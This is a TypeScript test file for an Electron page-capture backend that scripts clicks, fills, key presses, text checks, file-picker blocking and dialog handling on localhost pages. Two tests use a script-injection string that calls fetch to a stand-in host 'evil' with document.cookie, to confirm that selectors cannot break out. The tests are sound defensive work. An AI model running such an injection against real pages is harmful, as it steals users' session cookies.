import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'

// A fake BrowserWindow just deep enough to drive the capture backend: it records
// the step scripts it is asked to run (answering from `results`, then `fallback`)
// and the input events sent to it, answers the page-text read with `pageText`, and
// finishes loading as soon as loadURL is called. It keeps the options the window
// was built with. Its DevTools client logs each command (alongside each load, in
// `log`), fails the one named `cdpFails`, and lets a test deliver protocol events
// through `cdpEvent`.
const fake = vi.hoisted(() => {
  // Two BGRA pixels of different colors: a page that has painted something.
  const PAGE_BITMAP = Buffer.from([0xe5, 0x88, 0x1e, 0xff, 0xff, 0xff, 0xff, 0xff])
  const state = {
    results: [] as unknown[],
    fallback: 'ok' as unknown,
    pageText: '' as unknown,
    scripts: [] as string[],
    inputs: [] as unknown[],
    /** Every page script run, the page-text read included, with its user-gesture flag. */
    gestures: [] as boolean[],
    log: [] as string[],
    cdpParams: new Map<string, unknown>(),
    cdpFails: '',
    cdpListeners: [] as ((event: unknown, method: string, params: unknown) => void)[],
    /** Deliver a DevTools protocol event to every listener on the page's client. */
    cdpEvent: (method: string, params: unknown = {}): void => {
      for (const listener of state.cdpListeners) listener(null, method, params)
    },
    windowOptions: null as { webPreferences?: Record<string, unknown> } | null,
    /** Called as each URL loads, before it finishes, so a test can raise protocol events. */
    onLoad: (_url: string): void => {},
    /** Called with each step script before it answers, so a test can raise protocol events. */
    onScript: (_script: string): void => {},
    /** Step scripts never answer, as on a page whose main thread is blocked. */
    hang: false,
    /** How many times a capture window was destroyed. */
    destroyed: 0,
    /** What the page's getURL answers (null: http://localhost:3000/). */
    url: null as string | null,
    /** Page loads (after the blank page) navigate within the document: only did-navigate-in-page fires. */
    sameDocumentLoads: false,
    /** Page scripts answer only after this many ms, as over a real IPC round trip. */
    answerAfterMs: 0,
    /** What each capturePage returns, in order; once empty, a page with two colors. */
    captures: [] as { bitmap: Buffer; png: string }[],
    /** Each capturePage and invalidate call, in order. */
    frames: [] as string[],
    /** Whether the window delivers a frame after it is invalidated. */
    paints: true,
    /** The most recently built window's webContents. */
    lastWebContents: null as { listenerCount(event: string): number } | null
  }
  type Listener = (...args: unknown[]) => void
  class FakeWebContents {
    private handlers = new Map<string, Listener[]>()
    on(event: string, fn: Listener): this {
      this.handlers.set(event, [...(this.handlers.get(event) ?? []), fn])
      return this
    }
    once(event: string, fn: Listener): this {
      const wrapped = (...args: unknown[]): void => {
        this.removeListener(event, wrapped)
        fn(...args)
      }
      return this.on(event, wrapped)
    }
    removeListener(event: string, fn: Listener): this {
      this.handlers.set(event, (this.handlers.get(event) ?? []).filter((h) => h !== fn))
      return this
    }
    listenerCount(event: string): number {
      return this.handlers.get(event)?.length ?? 0
    }
    emit(event: string, ...args: unknown[]): void {
      for (const h of [...(this.handlers.get(event) ?? [])]) h(...args)
    }
    setFrameRate(): void {}
    setWindowOpenHandler(): void {}
    debugger = {
      attached: false,
      isAttached(): boolean {
        return this.attached
      },
      attach(): void {
        this.attached = true
      },
      detach(): void {
        this.attached = false
      },
      async sendCommand(method: string, params?: unknown): Promise<unknown> {
        state.log.push(`cdp ${method}`)
        state.cdpParams.set(method, params)
        if (method === state.cdpFails) throw new Error(`'${method}' wasn't found`)
        return {}
      },
      on(_event: string, listener: (event: unknown, method: string, params: unknown) => void): void {
        state.cdpListeners.push(listener)
      }
    }
    getURL(): string {
      return state.url ?? 'http://localhost:3000/'
    }
    isLoading(): boolean {
      return false
    }
    async executeJavaScript(script: string, userGesture?: boolean): Promise<unknown> {
      state.gestures.push(userGesture === true)
      if (script.includes('b.innerText.slice(')) return state.pageText
      state.scripts.push(script)
      state.onScript(script)
      if (state.hang) return new Promise<never>(() => {})
      const answer = state.results.length ? state.results.shift() : state.fallback
      if (state.answerAfterMs) await new Promise((r) => setTimeout(r, state.answerAfterMs))
      return answer
    }
    sendInputEvent(event: unknown): void {
      state.inputs.push(event)
    }
    async capturePage(): Promise<{ isEmpty: () => boolean; toBitmap: () => Buffer; toPNG: () => Buffer }> {
      state.frames.push('capture')
      const shot = state.captures.shift() ?? { bitmap: PAGE_BITMAP, png: 'PNG' }
      return { isEmpty: () => shot.bitmap.length === 0, toBitmap: () => shot.bitmap, toPNG: () => Buffer.from(shot.png) }
    }
    invalidate(): void {
      state.frames.push('invalidate')
      // The window repaints asynchronously, as the offscreen compositor does.
      if (state.paints) setTimeout(() => this.emit('paint'), 10)
    }
  }
  class BrowserWindow {
    webContents = new FakeWebContents()
    constructor(options: { webPreferences?: Record<string, unknown> }) {
      state.windowOptions = options
      state.lastWebContents = this.webContents
    }
    async loadURL(url: string): Promise<void> {
      state.log.push(`load ${url}`)
      state.onLoad(url)
      if (state.sameDocumentLoads && url !== 'about:blank') {
        // A hash change: Chromium reports it in-page, and here loadURL never settles,
        // so only that event can end the load.
        this.webContents.emit('did-navigate-in-page', null, url, true)
        return new Promise<never>(() => {})
      }
      this.webContents.emit('did-finish-load')
    }
    getTitle(): string {
      return ''
    }
    isDestroyed(): boolean {
      return false
    }
    destroy(): void {
      state.destroyed++
    }
  }
  const ses = {
    webRequest: { onBeforeRequest: () => {}, onSendHeaders: () => {}, onCompleted: () => {}, onErrorOccurred: () => {} },
    on: () => {},
    setPermissionRequestHandler: () => {},
    clearStorageData: async () => {}
  }
  return { state, BrowserWindow, session: { fromPartition: () => ses }, PAGE_BITMAP }
})
vi.mock('electron', () => ({ BrowserWindow: fake.BrowserWindow, session: fake.session }))

const {
  BLANK_RECAPTURES,
  FRAME_WAIT_MS,
  INVALID_SELECTOR,
  PAGE_TEXT_SCRIPT,
  captureUntilPainted,
  isUniformBitmap,
  PRESS_INPUT,
  dialogConsoleEntry,
  expectTextError,
  stepScript,
  textScript,
  visibleScript,
  isFragmentOnlyChange,
  wireLocalhostCapture
} = await import('./localhostCapture')
const { browserBackendOrNull, resetBrowserBackend } = await import('./agent/browserSession')
const { PRESS_KEYS, REDACTED_PASSWORD, STEP_TIMEOUT_MS, captureLocalhost, resetCaptureBackend } = await import(
  './agent/viewlocalhost'
)

describe('step scripts', () => {
  it('embeds selector and value as JSON literals, so they cannot break out', () => {
    const evil = `"); fetch("http://evil/"+document.cookie); ("`
    const fill = stepScript({ action: 'fill', selector: evil, value: evil })
    expect(fill).toContain(JSON.stringify(evil))
    expect(fill).not.toContain(`querySelector("${evil}")`)
    // The literal parses as a single string expression.
    expect(() => new Function(`return ${JSON.stringify(evil)}`)).not.toThrow()
  })

  it('guards native dialogs before acting and refuses file inputs', () => {
    for (const s of [
      stepScript({ action: 'click', selector: '#x' }),
      stepScript({ action: 'fill', selector: '#x', value: 'v' })
    ]) {
      expect(s).toContain('window.alert =')
      expect(s).toContain('window.confirm =')
      expect(s).toContain("'file inputs are not supported'")
    }
  })

  it('fills through the native value setter and fires input and change', () => {
    const s = stepScript({ action: 'fill', selector: '#x', value: 'v' })
    expect(s).toContain("getOwnPropertyDescriptor(Object.getPrototypeOf(el), 'value')")
    expect(s).toContain("new Event('input', { bubbles: true })")
    expect(s).toContain("new Event('change', { bubbles: true })")
  })

  it('tells the backend when a fill typed into a password field', () => {
    expect(stepScript({ action: 'fill', selector: '#x', value: 'v' })).toContain(
      `el.type === 'password' ? "ok:password" : 'ok'`
    )
  })

  it('reports an invalid selector from inside the page instead of throwing', () => {
    for (const s of [
      stepScript({ action: 'click', selector: '##' }),
      stepScript({ action: 'dblclick', selector: '##' }),
      stepScript({ action: 'press', key: 'Enter', selector: '##' })
    ]) {
      expect(s).toContain(`return ${JSON.stringify(INVALID_SELECTOR)}`)
    }
    expect(visibleScript('##')).toContain("return 'invalid'")
  })

  it('says which selector syntax works when one is invalid', () => {
    expect(INVALID_SELECTOR).toMatch(/^invalid CSS selector/)
    expect(INVALID_SELECTOR).toContain('only standard CSS')
    expect(INVALID_SELECTOR).toContain(':contains()')
    expect(INVALID_SELECTOR).toContain(':has-text()')
  })

  it('double-clicks with the full event sequence a real double click produces', () => {
    const s = stepScript({ action: 'dblclick', selector: '.todo label' })
    expect(s).toContain(JSON.stringify('.todo label'))
    expect(s).toContain('window.alert =')
    expect(s).toContain("'file inputs are not supported'")
    expect(s).toContain("for (const detail of [1, 2])")
    expect(s).toContain("['mousedown', 'mouseup', 'click']")
    expect(s).toContain("new MouseEvent('dblclick', { ...at, detail: 2 })")
  })

  it('focuses a press target and fails when it cannot take focus', () => {
    const s = stepScript({ action: 'press', key: 'Enter', selector: '#new' })
    expect(s).toContain(JSON.stringify('#new'))
    expect(s).toContain('el.focus()')
    expect(s).toContain("if (document.activeElement !== el) return 'the element cannot take keyboard focus'")
    expect(s).toContain("'file inputs are not supported'")
  })

  it('guards dialogs and refuses a focused file input for a press without a selector', () => {
    const s = stepScript({ action: 'press', key: 'Space' })
    expect(s).toContain('window.alert =')
    expect(s).not.toContain('querySelector')
    expect(s).toContain("document.activeElement.type === 'file'")
  })

  it('matches expect_text on visible rendered text, whitespace- and case-insensitively', () => {
    const s = textScript({ action: 'expect_text', text: 'Buy  Milk', absent: false, timeoutMs: 1 })
    expect(s).toContain(JSON.stringify('Buy  Milk'))
    expect(s).toContain("replace(/\\s+/g, ' ').trim().toLowerCase()")
    expect(s).toContain('el.innerText')
    expect(s).toContain('el.checkVisibility({ visibilityProperty: true })')
    // Page-wide without a selector, every matching element with one.
    expect(s).toContain('const els = document.body ? [document.body] : [];')
    const scoped = textScript({ action: 'expect_text', text: 'x', selector: '.todo li', absent: false, timeoutMs: 1 })
    expect(scoped).toContain(`document.querySelectorAll(${JSON.stringify('.todo li')})`)
    expect(scoped).toContain("catch { return 'invalid'; }")
  })

  it('embeds expect_text text and selector as JSON literals, so they cannot break out', () => {
    const evil = `"); fetch("http://evil/"+document.cookie); ("`
    const s = textScript({ action: 'expect_text', text: evil, selector: evil, absent: false, timeoutMs: 1 })
    expect(s.split(JSON.stringify(evil)).length - 1).toBe(2)
    expect(s).not.toContain(`norm("${evil}")`)
  })

  it('explains an expect_text failure from the last check', () => {
    const step = { action: 'expect_text' as const, text: 'x', absent: false, timeoutMs: 3000 }
    expect(expectTextError(step, 'missing')).toBe('the text is not visible within 3000ms')
    expect(expectTextError(step, undefined)).toBe('the text is not visible within 3000ms')
    expect(expectTextError({ ...step, absent: true }, 'found')).toBe('the text is still visible after 3000ms')
    expect(expectTextError({ ...step, selector: 'li' }, 'none')).toBe('no visible element matches the selector')
    expect(expectTextError({ ...step, absent: true, selector: 'li' }, 'none')).toBe(
      'no visible element matches the selector'
    )
    expect(expectTextError(step, 'none')).toBe('the page has no visible body')
  })

  it('reads page text from the rendered body only, capped in the page', () => {
    expect(PAGE_TEXT_SCRIPT).toContain('b.getClientRects().length ? b.innerText.slice(0, 50000)')
  })

  it('checks visibility, not just presence, for wait_for', () => {
    const s = visibleScript('.dashboard')
    expect(s).toContain('getBoundingClientRect')
    expect(s).toContain("s.display !== 'none'")
  })
})

describe('press key mapping', () => {
  it('maps every press key, with a char event only for Enter and Space', () => {
    expect(Object.keys(PRESS_INPUT).sort()).toEqual([...PRESS_KEYS].sort())
    const typing = Object.entries(PRESS_INPUT)
      .filter(([, v]) => v.char)
      .map(([k]) => k)
    expect(typing.sort()).toEqual(['Enter', 'Space'])
    expect(PRESS_INPUT.ArrowUp.keyCode).toBe('Up')
  })
})

describe('steps in the Electron backend', () => {
  beforeEach(() => {
    vi.useFakeTimers()
    fake.state.results = []
    fake.state.fallback = 'ok'
    fake.state.pageText = ''
    fake.state.scripts = []
    fake.state.inputs = []
    wireLocalhostCapture()
  })
  afterEach(() => {
    vi.useRealTimers()
    resetCaptureBackend()
  })

  const capture = async (
    steps: Parameters<typeof captureLocalhost>[0]['steps']
  ): ReturnType<typeof captureLocalhost> => {
    const p = captureLocalhost({ url: 'http://localhost:3000', steps })
    await vi.runAllTimersAsync()
    return p
  }

  it('focuses the target, then sends Enter as real input with its char event', async () => {
    const cap = await capture([{ action: 'press', key: 'Enter', selector: '#new' }])
    expect(cap.steps).toEqual([{ step: 'press Enter on "#new"', ok: true }])
    expect(fake.state.scripts).toHaveLength(1)
    expect(fake.state.scripts[0]).toContain('el.focus()')
    expect(fake.state.inputs).toEqual([
      { type: 'keyDown', keyCode: 'Enter' },
      { type: 'char', keyCode: 'Enter' },
      { type: 'keyUp', keyCode: 'Enter' }
    ])
  })

  it('sends a non-typing key to whatever has focus, without a char event', async () => {
    const cap = await capture([{ action: 'press', key: 'ArrowUp' }])
    expect(cap.steps).toEqual([{ step: 'press ArrowUp', ok: true }])
    expect(fake.state.inputs).toEqual([
      { type: 'keyDown', keyCode: 'Up' },
      { type: 'keyUp', keyCode: 'Up' }
    ])
  })

  it('sends no key when the target cannot take focus', async () => {
    fake.state.results = ['the element cannot take keyboard focus']
    const cap = await capture([
      { action: 'press', key: 'Enter', selector: 'div' },
      { action: 'press', key: 'Escape' }
    ])
    expect(cap.steps).toEqual([
      { step: 'press Enter on "div"', ok: false, error: 'the element cannot take keyboard focus' }
    ])
    expect(fake.state.inputs).toEqual([])
  })

  it('double-clicks through a page script, never synthesized OS input', async () => {
    const cap = await capture([{ action: 'dblclick', selector: '.todo label' }])
    expect(cap.steps).toEqual([{ step: 'double-click ".todo label"', ok: true }])
    expect(fake.state.scripts[0]).toContain("new MouseEvent('dblclick'")
    expect(fake.state.inputs).toEqual([])
  })

  it('reports the standard-CSS hint when wait_for gets an unparseable selector', async () => {
    fake.state.results = ['invalid']
    const cap = await capture([{ action: 'wait_for', selector: "button:has-text('All')", timeoutMs: 1000 }])
    expect(cap.steps).toEqual([
      { step: `wait for "button:has-text('All')"`, ok: false, error: INVALID_SELECTOR }
    ])
  })
})

describe('expect_text and page text in the Electron backend', () => {
  beforeEach(() => {
    vi.useFakeTimers()
    fake.state.results = []
    fake.state.fallback = 'ok'
    fake.state.pageText = ''
    fake.state.scripts = []
    fake.state.inputs = []
    wireLocalhostCapture()
  })
  afterEach(() => {
    vi.useRealTimers()
    resetCaptureBackend()
  })

  const capture = async (
    steps: Parameters<typeof captureLocalhost>[0]['steps']
  ): ReturnType<typeof captureLocalhost> => {
    const p = captureLocalhost({ url: 'http://localhost:3000', steps })
    await vi.runAllTimersAsync()
    return p
  }
  const expectText = (over: { absent?: boolean; selector?: string } = {}) => ({
    action: 'expect_text' as const,
    text: 'Buy milk',
    absent: over.absent ?? false,
    timeoutMs: 1000,
    ...(over.selector ? { selector: over.selector } : {})
  })

  it('passes once the text shows up', async () => {
    fake.state.results = ['missing', 'missing', 'found']
    const cap = await capture([expectText()])
    expect(cap.steps).toEqual([{ step: 'expect text "Buy milk"', ok: true }])
    expect(fake.state.scripts).toHaveLength(3)
  })

  it('fails when the text never shows up', async () => {
    fake.state.fallback = 'missing'
    const cap = await capture([expectText(), { action: 'press', key: 'Enter' }])
    expect(cap.steps).toEqual([
      { step: 'expect text "Buy milk"', ok: false, error: 'the text is not visible within 1000ms' }
    ])
  })

  it('passes absent once the text is gone, and fails while it stays', async () => {
    fake.state.results = ['found', 'missing']
    expect((await capture([expectText({ absent: true })])).steps).toEqual([
      { step: 'expect no text "Buy milk"', ok: true }
    ])
    fake.state.scripts = []
    fake.state.fallback = 'found'
    expect((await capture([expectText({ absent: true })])).steps).toEqual([
      { step: 'expect no text "Buy milk"', ok: false, error: 'the text is still visible after 1000ms' }
    ])
  })

  it('never passes absent vacuously when the scope matches nothing', async () => {
    fake.state.fallback = 'none'
    const cap = await capture([expectText({ absent: true, selector: '.todo-lsit li' })])
    expect(cap.steps).toEqual([
      {
        step: 'expect no text "Buy milk" in ".todo-lsit li"',
        ok: false,
        error: 'no visible element matches the selector'
      }
    ])
  })

  it('fails at once on an unparseable scope selector', async () => {
    fake.state.results = ['invalid']
    const cap = await capture([expectText({ selector: "li:contains('Buy')" })])
    expect(cap.steps?.[0]).toMatchObject({ ok: false, error: INVALID_SELECTOR })
    expect(fake.state.scripts).toHaveLength(1)
  })

  it('returns the page text after the steps', async () => {
    fake.state.pageText = 'todos\n\n  Buy milk  \n1 item left'
    const cap = await capture([{ action: 'press', key: 'Enter' }])
    expect(cap.pageText).toBe('todos\nBuy milk\n1 item left')
  })

  it('omits the page text when the read returns something other than text', async () => {
    fake.state.pageText = undefined
    const cap = await capture([])
    expect('pageText' in cap).toBe(false)
  })

  it('scrubs a value typed into a password field from the page text, but not other fills', async () => {
    fake.state.results = ['ok:password', 'ok']
    fake.state.pageText = 'Hi alice@example.test, your password is test-only-pass'
    const cap = await capture([
      { action: 'fill', selector: '#password', value: 'test-only-pass' },
      { action: 'fill', selector: '#email', value: 'alice@example.test' }
    ])
    expect(cap.steps?.every((s) => s.ok)).toBe(true)
    expect(cap.pageText).toBe(`Hi alice@example.test, your password is ${REDACTED_PASSWORD}`)
  })
})

describe('file pickers in the Electron backend', () => {
  beforeEach(() => {
    vi.useFakeTimers()
    Object.assign(fake.state, {
      results: [],
      fallback: 'ok',
      pageText: '',
      scripts: [],
      inputs: [],
      gestures: [],
      log: [],
      cdpParams: new Map(),
      cdpFails: '',
      cdpListeners: [],
      windowOptions: null,
      onLoad: () => {},
      onScript: () => {}
    })
    wireLocalhostCapture()
  })
  afterEach(() => {
    vi.useRealTimers()
    resetCaptureBackend()
  })

  const capture = async (input: Omit<Parameters<typeof captureLocalhost>[0], 'url'>): ReturnType<typeof captureLocalhost> => {
    const p = captureLocalhost({ url: 'http://localhost:3000', ...input })
    await vi.runAllTimersAsync()
    return p
  }

  it('arms file-chooser interception on a blank page before the real one loads', async () => {
    await capture({})
    expect(fake.state.log).toEqual([
      'load about:blank',
      'cdp Page.enable',
      'cdp Page.setInterceptFileChooserDialog',
      'load http://localhost:3000/'
    ])
    expect(fake.state.cdpParams.get('Page.setInterceptFileChooserDialog')).toEqual({ enabled: true, cancel: true })
  })

  it('refuses every step, and gives the page no user gesture, when pickers cannot be blocked', async () => {
    fake.state.cdpFails = 'Page.setInterceptFileChooserDialog'
    const cap = await capture({
      steps: [
        { action: 'click', selector: 'label[for=avatar]' },
        { action: 'press', key: 'Enter' }
      ]
    })
    expect(cap.steps).toEqual([
      {
        step: 'click "label[for=avatar]"',
        ok: false,
        error: 'steps are unavailable: file pickers could not be blocked in this page'
      }
    ])
    expect(fake.state.scripts).toEqual([])
    expect(fake.state.inputs).toEqual([])
    expect(fake.state.gestures.every((g) => !g)).toBe(true)
  })

  it('tells the model when a step opened a picker that was cancelled', async () => {
    // The click lands on a label for a file input: the browser intercepts the picker.
    fake.state.onScript = (script) => {
      if (script.includes('el.click()')) fake.state.cdpEvent('Page.fileChooserOpened', { mode: 'selectSingle' })
    }
    const cap = await capture({ steps: [{ action: 'click', selector: 'label[for=avatar]' }] })
    expect(cap.steps).toEqual([{ step: 'click "label[for=avatar]"', ok: true }])
    expect(cap.console).toContain('WARNING: [file chooser] cancelled: view_localhost cannot choose files')
  })

  it('reads the page and measures a selector without a user gesture', async () => {
    fake.state.pageText = 'Hello'
    await capture({ selector: '#hero' })
    expect(fake.state.gestures.length).toBeGreaterThanOrEqual(2) // the rect, then the page text
    expect(fake.state.gestures.every((g) => !g)).toBe(true)
  })
})

describe('dialogs in the Electron backend', () => {
  beforeEach(() => {
    vi.useFakeTimers()
    Object.assign(fake.state, {
      results: [],
      fallback: 'ok',
      pageText: '',
      scripts: [],
      inputs: [],
      gestures: [],
      log: [],
      cdpParams: new Map(),
      cdpFails: '',
      cdpListeners: [],
      windowOptions: null,
      onLoad: () => {},
      onScript: () => {}
    })
    wireLocalhostCapture()
  })
  afterEach(() => {
    vi.useRealTimers()
    resetCaptureBackend()
  })

  const capture = async (input: Omit<Parameters<typeof captureLocalhost>[0], 'url'>): ReturnType<typeof captureLocalhost> => {
    const p = captureLocalhost({ url: 'http://localhost:3000', ...input })
    await vi.runAllTimersAsync()
    return p
  }

  const dialog = (type: string, message: string): object => ({
    frameId: 'F1',
    url: 'http://localhost:3000/',
    message,
    type,
    hasBrowserHandler: true,
    defaultPrompt: ''
  })

  it('turns native dialogs off, so a page cannot block its load or put one on screen', async () => {
    await capture({})
    expect(fake.state.windowOptions?.webPreferences).toMatchObject({ offscreen: true, disableDialogs: true })
  })

  it('reports dialogs the page raised while loading, and the steps after them still run', async () => {
    // A page script calls alert() and confirm() on load; the browser dismisses both.
    fake.state.onLoad = (url) => {
      if (url === 'about:blank') return
      fake.state.cdpEvent('Page.javascriptDialogOpening', dialog('alert', 'hi from load'))
      fake.state.cdpEvent('Page.javascriptDialogClosed', { frameId: 'F1', result: false, userInput: '' })
      fake.state.cdpEvent('Page.javascriptDialogOpening', dialog('confirm', 'Leave this page?'))
    }
    const cap = await capture({ steps: [{ action: 'click', selector: '#save' }] })
    expect(cap.loadError).toBeUndefined()
    expect(cap.steps).toEqual([{ step: 'click "#save"', ok: true }])
    expect(cap.console).toEqual(['INFO: [alert] hi from load', 'INFO: [confirm] Leave this page? (answered cancel)'])
  })

  it('says how each kind of dismissed dialog was answered', () => {
    expect(dialogConsoleEntry(dialog('alert', 'Saved'))).toEqual({ level: 'info', text: '[alert] Saved' })
    expect(dialogConsoleEntry(dialog('confirm', 'Delete?')).text).toBe('[confirm] Delete? (answered cancel)')
    expect(dialogConsoleEntry(dialog('beforeunload', '')).text).toBe(
      '[beforeunload] (answered stay: navigation cancelled)'
    )
    // Malformed params still produce a line rather than throwing.
    expect(dialogConsoleEntry(undefined).text).toBe('[dialog] (answered cancel)')
    expect(dialogConsoleEntry({ type: 7, message: { toString: () => 'x' } }).text).toBe('[dialog] (answered cancel)')
  })
})

describe('a blocked page in the Electron backend', () => {
  beforeEach(() => {
    vi.useFakeTimers()
    fake.state.results = []
    fake.state.fallback = 'ok'
    fake.state.pageText = ''
    fake.state.scripts = []
    fake.state.inputs = []
    fake.state.hang = true
    fake.state.destroyed = 0
    wireLocalhostCapture()
  })
  afterEach(() => {
    fake.state.hang = false
    vi.useRealTimers()
    resetCaptureBackend()
  })

  it('ends a wait_for at its own timeout even though the page never answers', async () => {
    const p = captureLocalhost({
      url: 'http://localhost:3000',
      steps: [{ action: 'wait_for', selector: '.ok', timeoutMs: 1000 }]
    })
    await vi.advanceTimersByTimeAsync(2000)
    const cap = await p
    expect(cap.steps).toEqual([
      { step: 'wait for ".ok"', ok: false, error: 'no visible element matched within 1000ms' }
    ])
    expect(fake.state.scripts).toHaveLength(1)
    expect(fake.state.destroyed).toBe(1)
  })

  it('ends an expect_text at its own timeout even though the page never answers', async () => {
    const p = captureLocalhost({
      url: 'http://localhost:3000',
      steps: [{ action: 'expect_text', text: 'Done', absent: false, timeoutMs: 1000 }]
    })
    await vi.advanceTimersByTimeAsync(2000)
    const cap = await p
    expect(cap.steps?.[0]).toMatchObject({ ok: false })
    expect(fake.state.destroyed).toBe(1)
  })

  it('fails the capture and destroys the window when a click never returns', async () => {
    const p = captureLocalhost({ url: 'http://localhost:3000', steps: [{ action: 'click', selector: '#go' }] })
    const settled = expect(p).rejects.toThrow(/stopped responding/)
    await vi.advanceTimersByTimeAsync(STEP_TIMEOUT_MS + 1000)
    await settled
    expect(fake.state.destroyed).toBe(1)
  })
})

describe('loading pages in a browser session window', () => {
  beforeEach(() => {
    vi.useFakeTimers()
    Object.assign(fake.state, { results: [], fallback: 'ok', pageText: '', scripts: [], log: [], url: null })
    wireLocalhostCapture()
  })
  afterEach(() => {
    fake.state.sameDocumentLoads = false
    fake.state.url = null
    vi.useRealTimers()
    resetCaptureBackend()
    resetBrowserBackend()
  })

  const openPage = async () => {
    const p = browserBackendOrNull()!.open({ width: 800, height: 600 })
    await vi.runAllTimersAsync()
    return p
  }

  it('tells a hash change apart from a page load', () => {
    expect(isFragmentOnlyChange('http://localhost:5173/#/home', 'http://localhost:5173/#/settings')).toBe(true)
    expect(isFragmentOnlyChange('http://localhost:5173/', 'http://localhost:5173/#top')).toBe(true)
    expect(isFragmentOnlyChange('http://localhost:5173/#/home', 'http://localhost:5173/')).toBe(false)
    expect(isFragmentOnlyChange('http://localhost:5173/a#x', 'http://localhost:5173/b#x')).toBe(false)
    expect(isFragmentOnlyChange('about:blank', 'not a url')).toBe(false)
  })

  it('finishes a load that only changes the hash as soon as the page navigates in place', async () => {
    const page = await openPage()
    fake.state.url = 'http://localhost:5173/#/home'
    fake.state.sameDocumentLoads = true
    let settled: { loadError?: string } | undefined
    void page.load('http://localhost:5173/#/settings').then((r) => (settled = r))
    await vi.advanceTimersByTimeAsync(1000)
    expect(settled).toEqual({})
  })

  it('leaves no load listeners behind, however many pages it loads', async () => {
    const page = await openPage()
    for (let i = 0; i < 12; i++) {
      const p = page.load(`http://localhost:3000/${i}`)
      await vi.runAllTimersAsync()
      expect(await p).toEqual({})
    }
    const wc = fake.state.lastWebContents!
    expect(wc.listenerCount('did-fail-load')).toBe(0)
    expect(wc.listenerCount('did-finish-load')).toBe(0)
    expect(wc.listenerCount('did-navigate-in-page')).toBe(0)
  })
})

describe('a zero timeout in the Electron backend', () => {
  beforeEach(() => {
    vi.useFakeTimers()
    Object.assign(fake.state, { results: [], fallback: 'ok', pageText: '', scripts: [], inputs: [] })
    // The page answers after a real round trip, never within 0 ms.
    fake.state.answerAfterMs = 5
    wireLocalhostCapture()
  })
  afterEach(() => {
    fake.state.answerAfterMs = 0
    vi.useRealTimers()
    resetCaptureBackend()
  })

  const capture = async (
    steps: Parameters<typeof captureLocalhost>[0]['steps']
  ): ReturnType<typeof captureLocalhost> => {
    const p = captureLocalhost({ url: 'http://localhost:3000', steps })
    await vi.runAllTimersAsync()
    return p
  }

  it('still checks expect_text once, and passes when the text is there', async () => {
    fake.state.results = ['found']
    const cap = await capture([{ action: 'expect_text', text: 'Welcome', absent: false, timeoutMs: 0 }])
    expect(cap.steps).toEqual([{ step: 'expect text "Welcome"', ok: true }])
    expect(fake.state.scripts).toHaveLength(1)
  })

  it('still checks absent expect_text once, and passes when the text is gone', async () => {
    fake.state.results = ['missing']
    const cap = await capture([{ action: 'expect_text', text: 'Welcome', absent: true, timeoutMs: 0 }])
    expect(cap.steps).toEqual([{ step: 'expect no text "Welcome"', ok: true }])
  })

  it('still checks wait_for once, and passes when the element is visible', async () => {
    fake.state.results = [true]
    const cap = await capture([{ action: 'wait_for', selector: '.ok', timeoutMs: 0 }])
    expect(cap.steps).toEqual([{ step: 'wait for ".ok"', ok: true }])
  })
})

describe('blank captures', () => {
  const WHITE = Buffer.alloc(16, 0xff)
  const image = (bitmap: Buffer, png = 'PNG') => ({
    isEmpty: () => bitmap.length === 0,
    toBitmap: () => bitmap,
    toPNG: () => Buffer.from(png)
  })

  it('calls a bitmap uniform only when every pixel is the same color', () => {
    expect(isUniformBitmap(WHITE)).toBe(true)
    expect(isUniformBitmap(Buffer.alloc(0))).toBe(true)
    expect(isUniformBitmap(fake.PAGE_BITMAP)).toBe(false)
    const lastPixelDiffers = Buffer.alloc(4000, 0xff)
    lastPixelDiffers[3996] = 0
    expect(isUniformBitmap(lastPixelDiffers)).toBe(false)
  })

  it('keeps a painted capture without waiting for another frame', async () => {
    const nextFrame = vi.fn(async () => {})
    const shot = await captureUntilPainted(async () => image(fake.PAGE_BITMAP, 'page'), nextFrame)
    expect(shot.toPNG().toString()).toBe('page')
    expect(nextFrame).not.toHaveBeenCalled()
  })

  it('waits for a frame and captures again when the first capture is blank', async () => {
    const shots = [image(WHITE, 'blank'), image(Buffer.alloc(0), 'empty'), image(fake.PAGE_BITMAP, 'page')]
    const nextFrame = vi.fn(async () => {})
    const shot = await captureUntilPainted(async () => shots.shift()!, nextFrame)
    expect(shot.toPNG().toString()).toBe('page')
    expect(nextFrame).toHaveBeenCalledTimes(2)
  })

  it('returns a page that really is one color after a bounded number of retries', async () => {
    const capture = vi.fn(async () => image(WHITE, 'blank'))
    const shot = await captureUntilPainted(capture, async () => {})
    expect(shot.toPNG().toString()).toBe('blank')
    expect(capture).toHaveBeenCalledTimes(1 + BLANK_RECAPTURES)
  })

  describe('in the Electron backend', () => {
    beforeEach(() => {
      vi.useFakeTimers()
      Object.assign(fake.state, { results: [], fallback: 'ok', pageText: '', scripts: [], log: [], captures: [], frames: [] })
      wireLocalhostCapture()
    })
    afterEach(() => {
      fake.state.paints = true
      fake.state.captures = []
      vi.useRealTimers()
      resetCaptureBackend()
    })

    const capture = async () => {
      const p = captureLocalhost({ url: 'http://localhost:3000/' })
      await vi.runAllTimersAsync()
      return p
    }

    it('returns the painted page when the first capture of a fresh window is blank', async () => {
      fake.state.captures = [{ bitmap: WHITE, png: 'blank' }]
      const result = await capture()
      expect(result.png.toString()).toBe('PNG')
      expect(fake.state.frames).toEqual([
        'capture',
        'invalidate',
        'capture'
      ])
      expect(fake.state.lastWebContents!.listenerCount('paint')).toBe(0)
    })

    it('does not stall when the window delivers no new frame', async () => {
      fake.state.paints = false
      fake.state.captures = [
        { bitmap: WHITE, png: 'blank' },
        { bitmap: WHITE, png: 'blank' },
        { bitmap: WHITE, png: 'blank' }
      ]
      const started = Date.now()
      const result = await capture()
      expect(result.png.toString()).toBe('blank')
      expect(Date.now() - started).toBeGreaterThanOrEqual(BLANK_RECAPTURES * FRAME_WAIT_MS)
      expect(fake.state.lastWebContents!.listenerCount('paint')).toBe(0)
    })
  })
})
